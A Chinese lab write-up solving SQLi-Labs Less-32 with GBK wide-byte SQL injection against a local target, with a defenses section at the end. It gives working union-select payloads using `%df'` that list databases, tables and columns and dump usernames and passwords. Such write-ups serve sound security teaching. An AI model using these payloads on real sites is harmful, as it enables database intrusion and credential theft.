# SQLi-Labs Less-32 宽字节注入 通关笔记

> 前 31 关的过滤都是"删掉/替换"。
>
> **L32 用了 `addslashes`——给引号加反斜杠。**
>
> 理论上很安全……除非数据库字符集是 GBK。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-32 (Bypass addslashes) |
| 地址 | `http://localhost/sqli-labs/Less-32/` |
| 参数 | GET `id` |
| 防护 | **`addslashes()` + `SET NAMES gbk`** |
| 回显位 | ✅ 有 |

---

## 二、后台代码

```php
function check_addslashes($string){
    $string = preg_replace('/'. preg_quote('\\') .'/', "\\\\\\", $string);
    $string = preg_replace('/([\x00-\x0F])/', '\\\$1', $string);
    $string = str_replace("'", "\\'", $string);
    return $string;
}

$id = check_addslashes($_GET['id']);
mysqli_query($con1, "SET NAMES gbk");     // ★ 关键
$sql = "SELECT * FROM users WHERE id='$id' LIMIT 0,1";
```

### 2.1 `addslashes` 做了什么

| 输入 | 输出 |
| --- | --- |
| `'` | `\'` |
| `"` | `\"` |
| `\` | `\\` |

**引号前面加了反斜杠，引号就"闭合不了"了。**

### 2.2 关键第二行

```php
mysqli_query($con1, "SET NAMES gbk");
```

**数据库连接被设成了 GBK 编码。**

**这就是漏洞的入口。**

---

## 三、我的解题步骤

### 步骤 1：先正常注入试试

```
?id=1'
```

**实测：没有报错，正常返回 Dumb。**

**因为 `'` 被转义成 `\'`，SQL 变成 `id='1\''`，引号配对成功（值是 `1\'`，转成数字 1）。**

### 步骤 2：加一个 GBK 字节

**payload：**

```
?id=-1%df' union select 1,0x41424344,3 -- 
```

**注意 `%df` 是 URL 编码的一个字节（0xDF）。**

**实测：页面出现 `ABCD`。**

**宽字节注入成功。**

---

## 四、原理分析

### 4.1 转义是怎么失败的

**你输入：**

```
%df'
```

**`addslashes` 处理：**

```
%df'  →  %df\'
```

**字节层面：**

```
DF 27   →   DF 5C 27
```

**`5C` 就是反斜杠 `\` 的十六进制。**

### 4.2 GBK 的"吃字节"特性

**GBK 是双字节编码：第一个字节范围 0x81–0xFE，第二个字节范围 0x40–0xFE。**

**看这两个字节：**

```
DF 5C
```

**0xDF 在 GBK 首字节范围内，0x5C 在次字节范围内 → 它们被"合并"成一个汉字。**

**`0xDF5C` 在 GBK 里是"運"字。**

**于是：**

```
DF 5C 27
└──┬──┘ └┬┘
 汉字運   单引号
```

**反斜杠被"吃掉"了，引号重新自由。**

### 4.3 条件：必须两个字节都合法

| 字节 | 要求 |
| --- | --- |
| 首字节 | 0x81–0xFE |
| 次字节 | 0x40–0xFE |
| **反斜杠 0x5C** | 在次字节范围内 ✅ |

**所以 0xDF 能"吞掉" 0x5C。**

**如果首字节用 0x5E（`^`，小于 0x81），就吞不掉。**

### 4.4 为什么必须 `SET NAMES gbk`

**如果连接字符集是 UTF-8，`DF 5C` 不会被当成一个字符。**

**UTF-8 里 0xDF 是"两字节字符的首字节"，0x5C 不合法 → 转义仍然有效。**

**所以宽字节注入的前提是：数据库连接使用 GBK/GB2312/BIG5 这类"双字节"字符集。**

### 4.5 一句话

> **转义符 `\` 被当成"汉字的后半个字节"，于是它不再转义任何东西。**

---

## 五、后续利用

### 5.1 爆库

```
?id=-1%df' union select 1,database(),3 -- 
```

**返回 `security`。**

### 5.2 爆表

```
?id=-1%df' union select 1,group_concat(table_name),3
from information_schema.tables where table_schema=database() -- 
```

### 5.3 爆字段时的一个坑

**`where table_name='users'` 里的 `'` 会被转义。**

**解决办法：用十六进制。**

```
?id=-1%df' union select 1,group_concat(column_name),3
from information_schema.columns
where table_name=0x7573657273 -- 
```

**`0x7573657273` = `users`，不需要引号。**

### 5.4 爆数据

```
?id=-1%df' union select 1,group_concat(username,0x3a,password),3 from users -- 
```

---

## 六、踩坑

### 坑 1：只写 `'` 不加 `%df`

**会被转义，注入不成立。**

### 坑 2：`%df` 写成了字面字符串

**必须是一个真实的字节（URL 里 `%df`）。**

**写成 `df`（两个字母）没用。**

### 坑 3：报错注入里用了引号

**`table_name='users'` 的引号会被转义。**

**用 `0x7573657273`。**

### 坑 4：以为任何字符集都能打

**只有 GBK/GB2312/BIG5 这类"双字节、次字节含 0x5C"的字符集可以。**

**UTF-8 不行。**

### 坑 5：`%df` 之后紧跟中文

**`%df` 必须紧挨着 `'`，中间不能有别的字符。**

---

## 七、防御

### 7.1 用 `mysqli_real_escape_string` + 正确字符集

```php
$link->set_charset('utf8mb4');     // 先设字符集
$id = $link->real_escape_string($_GET['id']);   // 再转义
```

**顺序很重要：先设字符集，再转义。**

**反过来（先转义、后设 GBK）就会出宽字节问题。**

### 7.2 根本解：预编译

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE id=? LIMIT 0,1");
$stmt->bind_param('s', $id);
$stmt->execute();
```

**预编译不走"字符串拼接"，所以宽字节无从下手。**

### 7.3 用 `utf8mb4`

```php
$mysqli->set_charset('utf8mb4');
```

**UTF-8 没有"次字节"概念，`0x5C` 不会被吞。**

---

## 八、总结

| 要点 | 内容 |
| --- | --- |
| 防护 | `addslashes` + GBK |
| 原理 | `DF 5C` 被当成一个汉字，反斜杠失效 |
| payload | `-1%df' union select ...` |
| 前提 | 连接字符集是 GBK |
| 坑 | 引号被转义 → 用十六进制 `0x...` |

**一句话**：

> **`addslashes` 把 `'` 变成 `\'`。**
> **但 GBK 把 `\` 当成了汉字的一半，于是 `'` 又自由了。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
- [PHP: addslashes](https://www.php.net/manual/zh/function.addslashes.php)
- [宽字节注入原理](https://owasp.org/www-community/attacks/SQL_Injection)
